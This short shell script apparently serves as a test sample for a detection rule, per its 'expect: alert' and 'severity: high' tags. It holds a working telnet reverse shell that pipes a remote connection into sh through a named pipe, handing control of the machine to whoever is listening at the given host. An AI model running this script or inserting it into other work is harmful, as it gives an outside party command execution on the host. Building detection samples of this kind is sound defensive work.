#!/bin/sh
# @file telnet-fifo.sh
# @brief Sh reads from telnet and writes to a named pipe that feeds telnet.
# @author Santiago Caicedo
#
# source: revshells.com, telnet
# mode: reverse-tcp
# needs: telnet mkfifo
# expect: alert
# rule: R2
# severity: high

f=$(mktemp -u) || exit 1
mkfifo "$f" || exit 1
telnet "$1" "$2" 0<"$f" | sh 1>"$f"
rm -f "$f"
